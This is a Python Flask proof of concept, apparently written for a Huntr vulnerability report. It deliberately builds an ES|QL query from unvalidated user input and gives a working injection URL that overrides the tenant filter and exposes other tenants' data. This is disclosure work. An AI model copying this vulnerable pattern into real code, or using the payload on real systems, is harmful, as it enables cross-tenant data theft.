"""Vulnerable multi-tenant Flask app demonstrating CWE-943 in elasticsearch-py
ES|QL query builder (ESQL.from_() source-index injection, v9.4.0 and earlier
without the PR #3422 patch).

Threat model:
  - Authenticated user belongs to tenant 'tenant-a' (carried in a session/JWT).
  - User can pick a 'source' (e.g. 'logs', 'metrics-2025-10') to search.
  - Server enforces tenant isolation by APPENDING a .where(tenant_id == 'tenant-a')
    clause to every query. This is a documented Elastic multi-tenancy pattern.

Bug:
  ESQL.from_(source) does not validate ES|QL pipeline delimiters in the
  source argument. An attacker controls 'source' and can inject earlier
  ES|QL pipeline commands (EVAL, KEEP, RENAME, DROP, etc.) BEFORE the
  appended WHERE, breaking tenant isolation.

This file is a PoC for a Huntr report. Do not deploy.
"""
import os

from elasticsearch import Elasticsearch
from elasticsearch.esql import ESQL
from flask import Flask, jsonify, request

ES_URL = os.environ.get("ES_URL", "http://localhost:9200")

app = Flask(__name__)
es = Elasticsearch(ES_URL, request_timeout=30)


def current_tenant() -> str:
    """Pretend this comes from a verified JWT / session."""
    return request.headers.get("X-Tenant", "tenant-a")


@app.route("/search")
def search():
    """Vulnerable endpoint.

    Pattern:
        query = ESQL.from_(user_input).where(server_policy_filter)

    The .where() clause is the tenant policy filter the application
    *believes* enforces isolation. It does not, because user_input is
    rendered into the FROM pipeline verbatim.
    """
    tenant = current_tenant()
    source = request.args.get("source", "logs")

    query = (
        ESQL.from_(source)
        .where(f'tenant_id == "{tenant}"')
        .keep("tenant_id", "message", "secret")
        .limit(100)
    )

    rendered = query.render()
    result = es.esql.query(query=rendered)

    return jsonify(
        {
            "rendered_query": rendered,
            "tenant_claimed_by_session": tenant,
            "columns": [c["name"] for c in result.body["columns"]],
            "rows": result.body["values"],
        }
    )


@app.route("/")
def index():
    return (
        "ES|QL source-index injection PoC. "
        "Try GET /search?source=logs (benign) "
        "vs GET /search?source=logs%20%7C%20EVAL%20tenant_id%20%3D%20%22tenant-a%22 (exploit)."
    )


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
